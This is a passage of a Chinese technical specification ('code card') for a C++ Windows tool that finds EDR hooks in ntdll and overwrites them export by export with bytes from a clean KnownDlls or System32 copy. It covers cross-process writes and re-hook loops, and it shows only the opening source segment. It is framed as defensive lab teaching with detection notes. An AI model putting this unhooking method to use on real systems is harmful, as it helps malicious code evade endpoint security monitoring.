# ntdll 按函数脱钩恢复（从干净副本 / KnownDlls 逐函数恢复被 hook 导出）（R-C2X-203）

语言/运行时：C++17（MSVC x64；单文件） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集）；`ntdll.dll` 的 `NtOpenSection`/`NtMapViewOfSection`/`NtUnmapViewOfSection` 在运行时经 `GetProcAddress` 解析原型，不链接 `ntdll.lib` ｜ 前提与权限：默认当前自有进程；跨进程 `<TARGET_PID>`（非 0）仅限已授权隔离靶场且须显式 `--allow-cross-process`，只读模式需 `PROCESS_QUERY_INFORMATION`(0x400)|`PROCESS_VM_READ`(0x10)，恢复另需 `PROCESS_VM_OPERATION`(0x8)|`PROCESS_VM_WRITE`(0x20)；目标须为 x64 非 WOW64、非拒绝访问的 PPL；KnownDlls 节对象打开需 `SECTION_QUERY|SECTION_MAP_READ`（0x5）；`ntdll` `.text` 页允许 `VirtualProtect(Ex)` 改为 `PAGE_EXECUTE_READWRITE`（ACG/EDR 内核阻断或 PPL 下可能失败） ｜ 动作：`GetModuleHandleW(L"ntdll.dll")` 取已加载基址 → `NtOpenSection(\KnownDlls\ntdll.dll)` + `NtMapViewOfSection(PAGE_READONLY)` 得干净映像视图（`auto` 不可读或版本不符退回 `CreateFileW` + `CreateFileMappingW` + `MapViewOfFile` 的 System32 文件映射）→ 解析两侧导出表按名字配对并跳过转发导出与非可执行 RVA → 导出 RVA 去重排序、按下一导出地址与节尾截断计算函数长度 → 按基址重定位换算期望字节后逐函数比较并备份 → 差异涉及页先记录逐页原保护，再 `VirtualProtect(Ex)(PAGE_EXECUTE_READWRITE)` → 本进程 `memcpy` / 跨进程 `WriteProcessMemory` 恢复 → 逐页还原原保护 → `FlushInstructionCache` → 多轮延迟复查识别重装钩子；`--selftest` 只读比对并做纯函数断言 ｜ 占位符：`<FUNCTION_LIST>`、`<CLEAN_SOURCE>`、`<TARGET_PID>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-203，是完整可编译的 C++17 单文件实现，源文件保存为 `ntdll逐函数脱钩恢复.cpp`（UTF-8 无 BOM）。与整节覆盖 `.text` 或重映射后切换函数指针的做法不同，本卡按**导出函数**粒度工作：先从 `\KnownDlls\ntdll.dll`（或 System32 磁盘文件映射）取得干净字节，按导出名配对、按导出地址间距截断出每个函数的字节范围，只把**确有差异**的函数区间写回已加载 `ntdll` 的对应位置，并在每轮恢复后立即复扫、在后续轮次间隔后复查是否被重新挂钩。

本卡的用途是面向防守方与学习者在隔离靶场理解三件事：一是「已知良好映像 → 导出级差异定位 → 最小范围恢复 → 循环校验」的机制组成与失败条件；二是脱钩后 `.text` 与干净副本重新一致这一状态变化对内存扫描和产品自检意味着什么；三是干净视图映射、页保护翻转和跨进程句柄/写入在 Sysmon、ETW-TI 与 EDR 模块完整性校验中的观测面。程序只做本机内存操作，不联网、不监听端口、不修改磁盘 `ntdll.dll`、不持久化、不针对第三方安全产品提供部署步骤；跨进程模式只面向自建或明确授权的靶场进程，且必须显式加 `--allow-cross-process`。在未被挂钩的干净进程上默认模式是幂等的：差异函数数为 0 时不调用 `VirtualProtect(Ex)`、不写任何代码字节。

配置注入、JSON Lines 日志、退出码与错误短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。机制与检测依据库内 [用户态钩子与解除：机制与源码拆解](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/机制与源码拆解.md)（第 3.3、3.5、5.1–5.6、6.1–6.4、8.1–8.2 节）、[检测映射](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/检测映射.md) 与 [UnhookMe 拆解注释](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/拆解注释/UnhookMe-动态解析与按文件去钩.md)。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`GetModuleHandleW` 取已加载基址，干净基址不能混用**。当前进程已加载 `ntdll` 的基址由 `GetModuleHandleW(L"ntdll.dll")` 取得（跨进程模式用 `CreateToolhelp32Snapshot(TH32CS_SNAPMODULE|TH32CS_SNAPMODULE32, pid)` 枚举模块取 `ntdll.dll` 的 `modBaseAddr`，并校验 `IsWow64Process` 排除 32 位/WOW64 目标）；本进程路径先核对模块完整路径等于 `GetSystemDirectoryW` 下的 `ntdll.dll`，防 DLL 搜索顺序劫持。干净副本有自己的映射基址 `cleanBase`，两套地址空间里的 RVA 相同但绝对地址不同，本卡一律按 RVA 解析并换算。
2. **KnownDlls 与 System32 文件两条来源的差别**。`\KnownDlls\ntdll.dll` 是 NT 对象命名空间里的节对象，不能用 `CreateFileW` 打开；用 `NtOpenSection`（`DesiredAccess = SECTION_QUERY|SECTION_MAP_READ = 0x5`，`OBJ_CASE_INSENSITIVE = 0x40`）取得句柄后**直接** `NtMapViewOfSection`（`InheritDisposition = ViewUnmap = 2`，`Win32Protect = PAGE_READONLY`），因为它本身已是映像节，无需再 `NtCreateSection`。它通常反映系统会话启动时的 ntdll 映像，Windows 更新后若磁盘文件已替换但尚未重启，KnownDlls 反而更可能与当前已加载 ntdll 同版本；缺点是节对象受 DACL/会话命名空间约束，可能返回 `STATUS_ACCESS_DENIED`（`0xC0000022`）或对象不存在。`CreateFileW` 打开 `%SystemRoot%\System32\ntdll.dll` 后必须再经 `CreateFileMappingW(..., PAGE_READONLY)` 和 `MapViewOfFile(..., FILE_MAP_READ, 0, 0, 0)` 两步，且得到的**不是映像布局而是原始文件布局**（见第 4 条）。
3. **严格 `known` 与自动回退 `auto`**。`<CLEAN_SOURCE>` 取 `auto`（默认）、`known` 或 `file`。`known` 只用 KnownDlls：权限拒绝退出 4（`E_PERM`）、对象不存在退出 1（`E_NOT_FOUND`）、其他原生状态失败退出 2（`E_INTERNAL`）。`auto` 先试 `known`，打开/映射失败或版本不符时记 WARN `source.fallback` 退回 `file`；若 `file` 也失败或版本不符，返回最后这次失败的退出码与短码。`file` 只用 System32 文件，不回退 KnownDlls。
4. **文件布局 RVA 换算与重定位修正是正确性底线**。`NtMapViewOfSection` 得到的是映像视图，导出 RVA 直接对应视图内偏移；`MapViewOfFile`（未指定 `SEC_IMAGE` 的数据映射）按文件原始布局映射，代码在节内的偏移是 `PointerToRawData + (rva - VirtualAddress)`，把 RVA 直接当偏移去文件视图里取字节会读错位置。本卡用 `cleanPtr` 按 `isImageView` 分支换算并核对节边界与映射长度。此外，干净映像视图映射在 `cleanBase`，其重定位指针值是 `cleanBase + offset`；原始磁盘文件未重定位，存的是 `PreferredImageBase + offset`；目标进程已加载模块在 `targetBase`，真正的指针值应为 `targetBase + offset`。因此本卡解析 `.reloc` 的 `IMAGE_REL_BASED_DIR64` 项，对每个函数区间内的重定位槽只截取与函数相交的字节做基址差值修正（公式分别为 `cleanViewVal - cleanBase + targetBase` 与 `diskVal - preferredBase + targetBase`，无符号模 2^64 运算天然兼容负滑动量），既不把重定位差异误判成钩子，也不把新视图地址拷进目标函数。
5. **按名字配对两份导出表、跳过转发导出、同地址别名去重**。分别解析干净副本与目标进程的 `IMAGE_EXPORT_DIRECTORY`（`AddressOfNames`、`AddressOfNameOrdinals`、`AddressOfFunctions`）得到 `导出名 -> RVA` 映射并按名字求交；只处理导出函数在可执行节（`IMAGE_SCN_MEM_EXECUTE`）内且非转发项的名字。转发项判据是 `funcRva` 落在导出目录范围 `[exportRva, exportRva + exportSize)` 内（导出目录通常在 `.rdata`），其内容是 `"MODULE.Function"` 字符串而非机器码，不能按代码拷贝；序号导出（不在 `AddressOfNames` 中）没有名字可供 `<FUNCTION_LIST>` 指定，本卡不计入按名字选中的集合并在注释中说明。`Nt*` 与 `Zw*` 在用户态常指向同一桩地址（见 [机制与源码拆解](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/机制与源码拆解.md) 第 6.3 节）：先按 `funcRva` 去重排序，同一 RVA 的多个名字合并为一个候选区间，选入恢复时同一区间只处理一次。
6. **函数长度 = 下一不同导出地址截断，并受本可执行节末尾约束**。对每个唯一代码 RVA 排序后，长度取 `min(下一个更大导出 RVA, 当前所在可执行节末尾 RVA) - 当前 RVA`：只用「下一导出地址」会把同名别名变成 0 长度，或在节尾最后一个导出后跨过节间空隙；只截到节尾则防止最后一个函数吞入后续节。单个区间长度超过 1 MiB 安全上限或所在节不可执行时跳过计数，不盲目分配或写回。恢复按整函数区间覆盖而非只写入口 5/32 字节，能处理函数体中部补丁，但**热补丁入口前 5 字节**（`patchAbove`）位于导出入口地址之前，不在本函数区间内，本卡不覆盖；`PAGE_GUARD` 页在读取前即被拒（退出 3），不触发 guard 异常、也不摘除 guard（对照 [机制与源码拆解](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/机制与源码拆解.md) 第 3.5 节）。
7. **EAT 改写与 `kernelbase` 层钩子不在字节恢复范围**。本卡先比对干净侧与目标侧同名导出的 RVA：若目标 EAT 项 RVA 被改（与干净 RVA 不等）或有名字缺失，`--selftest` 如实报告 `eat_mismatch`/`missing_exports` 但不写内存；正式恢复模式在任何写回前以 `E_VERIFY`（退出 3）拒绝，因为改函数体字节修不好指向别处的 EAT 表项，盲目按错 RVA 写回还会损坏无关代码。即使选中函数全部恢复为干净字节，也只代表**本次选中的导出区间**与干净副本一致；只有当 `<FUNCTION_LIST>` 为 `"*"` 且干净源与已加载映像同 build 时，所选非转发代码导出区间并集才覆盖整个 `.text` 中的导出代码（非导出内部代码、`.data`、IAT 不在覆盖范围）。`kernelbase.dll`、`kernel32.dll`、`amsi.dll` 等其他模块的钩子、内核回调与 ETW-TI 不受本卡影响。
8. **按页集合改保护与逐页基线恢复**。`VirtualProtect` 按页粒度生效：一个函数可能跨页，相邻函数也可能共享一页。本卡先把本轮全部差异函数预读原字节（备份）并算好期望干净字节（缩短可写窗口），收集所有涉及页的页对齐基址，用 `VirtualQuery`/`VirtualQueryEx` 记录每页自己的原始 `Protect`，再把涉及的页统一改为 `PAGE_EXECUTE_READWRITE`（`0x40`），本进程用 `memcpy`、跨进程用 `WriteProcessMemory` 写回；完成后逐页写回各自原始保护值（不统一写死 `PAGE_EXECUTE_READ`），再 `FlushInstructionCache`。改保护阶段中途失败只把已改页恢复原保护；写入阶段中途失败按已写逆序写回备份字节并恢复原保护；保护还原阶段失败时字节已是干净值，不做「写回旧钩子」式的逆向回滚，而是重试保护还原并按权限/内部错误退出。
9. **多轮循环校验与并发撕裂边界**。清单要求覆盖「EDR 持续重装钩子需循环校验」。本卡默认跑 3 轮（`--verify-rounds 1..50`）：第 1 轮立即扫描并恢复所有差异；第 2 轮起先 `Sleep(--round-delay-ms，默认 500 ms)` 再扫描，若发现差异重现记 `verify.rehook` WARN 与 `rehook_detections` 计数并再次恢复；每轮恢复后立刻复扫必须为 0，否则退出 3（`E_VERIFY`）。退出 0 的严格含义是「最后一次校验瞬间所选函数区间与干净副本完全一致」，不是永久承诺；若最后一次恢复后很快又被重装，需要外部持续遥测或更长时间窗口观察。本卡不冻结目标进程其他线程：写入函数区间非原子操作，高并发进程可能执行到半写状态，应在低并发/已静止的自建靶场进程内运行（多线程冻结对照见同目录 [x64内联钩子引擎.md](x64内联钩子引擎.md)）。
10. **跨进程 `<TARGET_PID>` 的最小权限与限制**。本卡把 D02 `<TARGET_PID>` 的编译默认宏设为 `0`，约定 `0`（或等于本进程 PID）走当前进程路径，避免 D02 通用示意值 `1234` 在未配置时误开其他进程；非 0 且非本进程 PID 时必须显式 `--allow-cross-process`，否则退出 1（`E_ARG`）。只读自检只请求 `0x410` 句柄权限，恢复模式才请求 `0x438`（含 `PROCESS_VM_WRITE` 0x20 与 `PROCESS_VM_OPERATION` 0x8）。跨进程恢复会在目标进程产生 `OpenProcess`、`ReadProcessMemory`、`VirtualProtectEx`、`WriteProcessMemory`、`FlushInstructionCache` 序列，对应 Sysmon EID 10 `ProcessAccess` 与 ETW-TI 跨进程事件；PPL、受保护进程或权限不足会在 `OpenProcess` 阶段返回 `E_PERM`（退出 4）。本卡干净源始终在本进程映射（不注入目标进程、不在目标进程加载 DLL），但跨进程目标的 ntdll 版本必须与干净源完全一致（`TimeDateStamp`、`SizeOfImage`、节布局逐项核对），不同补丁级别的另一台主机或 WOW64 目标均拒绝。
11. **ACG / CFG / CET 与指令缓存**。`ProcessDynamicCodePolicy`（ACG，`ProhibitDynamicCode`）禁止把映像页改为可写可执行时，`VirtualProtect`/`VirtualProtectEx` 通常失败并返回 `ERROR_ACCESS_DENIED`(5)，本卡归 `E_PERM`（退出 4）或回滚退出，不尝试绕过；CFG 与 CET 影子栈/IBT 不直接禁止改回原始字节，但恢复瞬间其他线程若正跳到已被部分覆盖的地址会失败。写入完成后显式调用 `FlushInstructionCache`（目标进程句柄 + 差异覆盖范围），不依赖编译器 `memcpy` 的隐式行为；自检 `--selftest` 全程只读，不改保护、不写内存、不刷缓存。

## 配置、占位符与日志

占位符按 D02 第 2 节与本卡需求行选取：`<TARGET_PID>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` 为 D02 已有项（其中 `<TARGET_PID>` 本卡编译默认宏取 `0` 表示当前进程，覆盖 D02 的示意默认 `1234`）；`<FUNCTION_LIST>`、`<CLEAN_SOURCE>` 为按需求行在本卡声明的占位符（未写入 D02 第 2 节固定表，跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<FUNCTION_LIST>`（本卡按需求行声明） | string，默认 `"*"`；`"*"` 或 1–1024 个逗号分隔导出名（`[A-Za-z_][A-Za-z0-9_]*`，单个 ≤128 字符，总长 ≤4096，不含空项） | `function_list` | `CSKF_FUNCTION_LIST` | `CSKF_FUNCTION_LIST_DEFAULT`（字符串宏） | `--function-list` | `"*"` 选全部非转发可执行代码导出区间；显式名单只处理列出的导出名（`Nt`/`Zw` 同址别名合并为一个区间）；名字不在干净 ntdll 非转发代码导出中退出 3（`E_VERIFY`） |
| `<CLEAN_SOURCE>`（本卡按需求行声明） | enum，默认 `auto`；取值 `auto`、`known`、`file`（对应 KnownDlls / System32 文件，不区分大小写） | `clean_source` | `CSKF_CLEAN_SOURCE` | `CSKF_CLEAN_SOURCE_DEFAULT`（字符串宏） | `--clean-source` | `known` 只用 `NtOpenSection(\KnownDlls\ntdll.dll)` + `NtMapViewOfSection`；`file` 只用 `CreateFileW` + `CreateFileMappingW` + `MapViewOfFile`；`auto` 先试 KnownDlls，失败或版本不符退回 System32 文件 |
| `<TARGET_PID>`（D02 2.5，默认覆盖） | uint32，D02 默认 `1234`；**本卡默认 `0`**，`0` 或本进程 PID 表示当前自有进程 | `target_pid`（JSON 整数，非字符串） | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT`（整数宏，默认 `0`） | `--target-pid` | 非 0 且非本进程 PID 时为跨进程目标，必须同时给 `--allow-cross-process`，PID 需存在且为非 WOW64 x64 进程；避开 PID 4 等系统进程 |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT`（字符串宏） | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与尾随内容；路径 ≤260 字符，不支持 `..` 约束由调用方目录控制 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT`（字符串宏） | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

本卡自有命令行选项（不作为占位符注入）：`--allow-cross-process`（确认跨进程目标已获授权，非 0 外部 PID 必填）、`--selftest`（只读比对与离线纯函数自检，不写内存、不改保护；即使 `target_pid` 非 0 也只申请只读句柄权限）、`--verify-rounds <1..50>`（默认 3）、`--round-delay-ms <0..10000>`（第 2 轮起的间隔毫秒，默认 500）、`--help`（打印用法后退出 0，不读配置）。

合并顺序：命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏。默认配置 `./cskf.json` 不存在时跳过 JSON 层并记 WARN `config.unknown_field` 之外的普通提示（见 `config.loaded` 中 `json=0`；默认缺失不报错）；显式 `--config` 或 `CSKF_CONFIG` 指定但文件不存在退出 1（`E_ARG`）、是目录退出 1、读取权限被拒退出 4（`E_PERM`）、其他 I/O 失败退出 2（`E_INTERNAL`）；JSON 语法错误、BOM、非 UTF-8、空文件、重复键、顶层非对象、尾随内容或超 1 MiB 退出 3（`E_JSON`）；JSON 字段类型不符（如 `log_level`/`function_list`/`clean_source` 不是字符串、`target_pid` 不是非负整数）退出 3（`E_VERIFY`）；枚举非法、名单格式非法、`target_pid` 越界或非零未带 `--allow-cross-process`、`log_level` 非枚举退出 1（`E_ARG`）。未知 JSON 字段忽略并对前 16 个字段名各记一条 WARN `config.unknown_field`（只记字段名，不打印字段值）。

隔离靶场 `cskf.json` 示例（仅本卡用到的字段，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "function_list": "*",
  "clean_source": "auto",
  "target_pid": 0,
  "log_level": "INFO"
}
```
条件：仅在已授权隔离靶场或自有测试进程使用，配置文件存于临时目录、用后删除，不提交入库；跨进程实验把 `target_pid` 改为自建靶进程 PID 后，运行命令还须显式追加 `--allow-cross-process`（本示例保持 `0` 即当前进程，开箱不会因示意 PID 去开其他进程）。JSON 不支持注释与尾随逗号。
检测/噪声：读取配置不产生内存写入或页保护翻转；`config.loaded` 只记 `clean_source`、名单模式（`all` 或项数）、作用域（`self`/`remote`）、日志级别和是否加载 JSON，不打印配置原文或完整名单字符串。

`stderr` 日志按 D02 第 4 节输出 JSON Lines（UTF-8 无 BOM、每行一个对象、行尾 `\n`），不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `ntdllunhook`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节）；可选 `err`、`bytes`（扫描事件表示差异字节数 `diff_bytes`，轮次事件表示本轮恢复写入字节数）、`duration_ms`（仅 `verify.wait` 的实测等待毫秒）。事件名：`config.loaded`、`config.unknown_field`（WARN）、`source.mapped`、`source.fallback`（WARN）、`integrity.before`、`integrity.scan`、`selftest.ok`、`round.verified`、`verify.wait`（DEBUG）、`verify.rehook`（WARN）、`protect.restore_failed`（WARN）、`unhook.done`、`fatal`（ERROR）。这些是**本程序自产日志**，不是 Sysmon/ETW 系统遥测。

一条虚构的成功流程日志示例（时间戳与计数均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"ntdllunhook","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: source=auto list=all scope=self log_level=INFO json=1"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"ntdllunhook","event":"source.mapped","session_id":"","task_id":"","rc":0,"msg":"clean view mapped read-only: source=known layout=image"}
{"ts":"2026-12-23T08:00:00.128Z","level":"INFO","component":"ntdllunhook","event":"integrity.before","session_id":"","task_id":"","rc":0,"msg":"initial comparison: selected_spans=1800 dirty_spans=2 diff_bytes=9","bytes":9}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"ntdllunhook","event":"round.verified","session_id":"","task_id":"","rc":0,"msg":"round 1/3 verified: dirty_before=2 bytes_restored=9 dirty_after=0","bytes":9}
{"ts":"2026-12-23T08:00:00.881Z","level":"INFO","component":"ntdllunhook","event":"unhook.done","session_id":"","task_id":"","rc":0,"msg":"per-function restore verified: rounds=3 rehook_detections=0 bytes_written=9","bytes":9}
```
条件：仅在已授权隔离靶场运行时查看；`stderr` 由调用方重定向到仅当前用户可读写的临时文件（如 `2>verify.jsonl`），用完删除，不提交入库；每行可用 `jq -c .` 校验，`verify.wait` 只在 `--log-level DEBUG` 时出现。
检测/噪声：日志只含来源类型、计数、字节数与短码，不含内存绝对地址、函数机器码、真实令牌或用户路径；程序不创建或追加自己的日志文件（`LOG_FILE` 不启用）。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 纯函数断言通过且只读扫描完成（此时 `dirty_spans` 是报告值，可为非 0 仍退出 0）；正式模式所有轮次恢复后即刻复扫差异均为 0 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值、`--verify-rounds`/`--round-delay-ms` 越界、`function_list`/`clean_source`/`log_level` 格式或枚举非法、`target_pid` 非合法 uint32 或非零未带 `--allow-cross-process`（`E_ARG`）；显式配置文件不存在或是目录（`E_ARG`）；严格 `known` 模式下 KnownDlls 对象不存在、目标 PID 未运行（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` | `NtOpenSection`/`NtMapViewOfSection` 非权限非不存在失败、解析 `Nt*` 导出指针失败；`CreateFileW`/`CreateFileMappingW`/`MapViewOfFile` 非权限失败；`OpenProcess`/`ReadProcessMemory`/`WriteProcessMemory`/`VirtualProtect(Ex)`/`FlushInstructionCache` 非权限失败、Toolhelp 模块快照失败、回滚写回失败；未预期 C++ 异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法/编码/BOM/重复键/顶层非对象/空文件/超 1 MiB（`E_JSON`）；JSON 字段类型不符（`E_VERIFY`）；目标非 x64 或 WOW64、模块路径不在 System32（本进程）、干净 PE 与已加载 ntdll 的 `TimeDateStamp`/`SizeOfImage`/节布局不符、PE 头/导出表/重定位表损坏或类型不支持、名单含不存在于干净代码导出的函数名、选中区间为空、目标 EAT RVA 不一致或名字缺失（正式恢复拒绝写入）、命中 `PAGE_GUARD`/非已提交/非 `MEM_IMAGE` 页、写回后即刻复扫仍有差异、离线自检断言失败（`E_VERIFY`） |
| 4 | `E_PERM` | 配置文件读取被拒；严格 `known` 模式 `NtOpenSection`/`NtMapViewOfSection` 返回 `STATUS_ACCESS_DENIED`（`auto` 模式下会先回退文件源）；`OpenProcess` 返回 `ERROR_ACCESS_DENIED`（PPL/权限不足）；`VirtualProtect`/`VirtualProtectEx`（含 ACG 阻断）或写入、读回返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS` |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ntdll逐函数脱钩恢复.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 本机工具命令提示符；Windows SDK 10.0.22621；输出 `ntdll逐函数脱钩恢复.exe`，`.exe`/`.obj` 编译产物不提交）。

校验：`ntdll逐函数脱钩恢复.exe --selftest`（先跑离线长度截断/转发过滤/别名合并/重定位公式断言，再只读映射干净源并扫描本进程 `ntdll`；期望 `stdout` 输出 `selftest ok: source=... writes=0` 且退出码 0，`stderr` 可用 `ntdll逐函数脱钩恢复.exe --selftest 2>verify.jsonl` 后 `jq -c . verify.jsonl` 逐行核对；`dirty_spans` 反映当前进程实际差异数）。

## 代码单元

源码按职责分为 14 段，下方每段依次给出 1–3 句解析、一个代码块和紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行 `// ntdll逐函数脱钩恢复.cpp 第 n/14 段` 标注注释）即得可由上述 `构建：`/`校验：` 处理的单文件程序 `ntdll逐函数脱钩恢复.cpp`。第 1–5 段为类型、日志与 D02 配置，第 6–8 段为目标进程内存原语、PE 解析与两条干净源映射，第 9–11 段为双侧导出配对、函数长度截断与重定位期望字节，第 12–14 段为扫描恢复回滚、循环校验自检与入口。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向；不写真实地址、凭据或令牌。

### 1. 文件头、编译宏、常量、NT 类型与共享配置结构

本段给出编译开关、标准库/Win32 头文件、D02 编译期默认宏、容量与 NTSTATUS 常量、`NtOpenSection` 等三个原生 API 的函数指针类型（避免依赖 SDK 未公开声明差异）、受控异常 `CardError`、命令行中间结构 `Options` 与合并后配置 `RuntimeConfig`。`NTAPI` 调用约定来自 `<windows.h>`，不链接 `ntdll.lib`。

`ntdll逐函数脱钩恢复.cpp` 第 1/14 段：文件头、编译开关、默认宏、常量与基础类型声明。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 1/14 段：文件头、编译开关、默认宏、常量与基础类型声明
// ntdll 按函数脱钩恢复（R-C2X-203）—— 防守方教学与已授权隔离靶场单文件实现。
// 调用链：GetModuleHandleW(L"ntdll.dll") -> NtOpenSection(\KnownDlls\ntdll.dll) ->
//   NtMapViewOfSection(只读)（auto 退回 CreateFileW + MapViewOfFile）-> 两侧导出按名配对 ->
//   按地址排序并以下一导出截断长度 -> VirtualProtect(PAGE_EXECUTE_READWRITE) -> memcpy ->
//   还原逐页保护 -> FlushInstructionCache -> 多轮复查重装。
// 边界：不联网、不改磁盘 DLL、不做持久化；跨进程恢复仅限显式授权的靶场进程。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：Toolhelp/WOW64/内存查询 API 基线
#endif
#include <windows.h>
#include <tlhelp32.h>
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwctype>
#include <exception>
#include <map>
#include <set>
#include <string>
#include <utility>
#include <vector>

// D02 第 2、6 节编译期默认宏：均可用 /D 在编译时覆盖；字符串宏带引号，PID 宏为整数值。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_FUNCTION_LIST_DEFAULT
#define CSKF_FUNCTION_LIST_DEFAULT "*"
#endif
#ifndef CSKF_CLEAN_SOURCE_DEFAULT
#define CSKF_CLEAN_SOURCE_DEFAULT "auto"
#endif
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 0  // 本卡约定 0=当前进程，避免默认打开 D02 示意 PID 1234
#endif

namespace {
// 容量与原生常量：名单上限防超长配置，导出函数区间上限防异常 PE 触发巨额分配。
constexpr SIZE_T kMaxCfgBytes = 1048576;        // 1 MiB，D02 配置文件上限
constexpr SIZE_T kMaxListChars = 4096;          // function_list 字符串最大长度
constexpr SIZE_T kMaxListItems = 1024;          // 显式导出名列表最多项数
constexpr SIZE_T kMaxSpanBytes = 1048576;       // 单个导出区间最大 1 MiB，超出跳过计数
constexpr SIZE_T kMaxNameChars = 128;           // 导出名字读取上限，防无 NUL 字符串越界
constexpr uint32_t kMaxExportNames = 65536;     // NumberOfNames 合理上限
constexpr uint32_t kMaxSections = 96;           // PE 节数合理上限
constexpr LONG kStatusAccessDenied = static_cast<LONG>(0xC0000022UL);
constexpr LONG kStatusNameNotFound = static_cast<LONG>(0xC0000034UL);
constexpr LONG kStatusPathNotFound = static_cast<LONG>(0xC000003AUL);
constexpr LONG kStatusUnsuccessful = static_cast<LONG>(0xC0000001UL);
constexpr ULONG kObjCaseInsensitive = 0x40;     // OBJ_CASE_INSENSITIVE
constexpr ULONG kViewUnmap = 2;                 // ViewUnmap：不随子进程继承视图
constexpr ACCESS_MASK kSectionReadQuery = SECTION_QUERY | SECTION_MAP_READ;  // 0x5

// NtUnicodeString / NtObjectAttributes：与 ntdll 原生布局一致的本地声明，避免依赖 winternl.h 差异。
struct NtUnicodeString { USHORT Length; USHORT MaximumLength; PWSTR Buffer; };
struct NtObjectAttributes {
    ULONG Length; HANDLE RootDirectory; NtUnicodeString* ObjectName;
    ULONG Attributes; PVOID SecurityDescriptor; PVOID SecurityQualityOfService;
};
// 三个原生 API 的原型 typedef；NTAPI 对应 x64 调用约定，返回 LONG 型 NTSTATUS（<0 表示失败）。
using PFN_NT_OPEN_SECTION = NTSTATUS (NTAPI*)(PHANDLE, ACCESS_MASK, NtObjectAttributes*);
using PFN_NT_MAP_VIEW = NTSTATUS (NTAPI*)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T,
                                          PLARGE_INTEGER, PSIZE_T, ULONG, ULONG, ULONG);
using PFN_NT_UNMAP_VIEW = NTSTATUS (NTAPI*)(HANDLE, PVOID);
// NtApi：运行时解析出的 ntdll 原生函数指针集合，仅用于本进程干净视图映射与释放。
struct NtApi {
    PFN_NT_OPEN_SECTION openSection = nullptr;
    PFN_NT_MAP_VIEW mapView = nullptr;
    PFN_NT_UNMAP_VIEW unmapView = nullptr;
};

// CardError：受控异常，code 取 D02 退出码 0–4，shortCode 取 E_* 短码；detail 不含绝对地址与凭据。
struct CardError : std::exception {
    int code;
    std::string shortCode, detail;
    CardError(int c, std::string sc, std::string d)
        : code(c), shortCode(std::move(sc)), detail(std::move(d)) {}
};
int g_logLevel = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR；loadConfig 校验后更新

// Options：命令行解析的原始值与来源标记；来源标记决定合并时能否覆盖下层配置。
struct Options {
    std::string configPath, logLevel, functionList, cleanSource, targetPid;
    bool explicitConfig = false, cliLogLevel = false, cliFunctionList = false;
    bool cliCleanSource = false, cliTargetPid = false;
    bool selftest = false, allowCrossProcess = false, help = false;
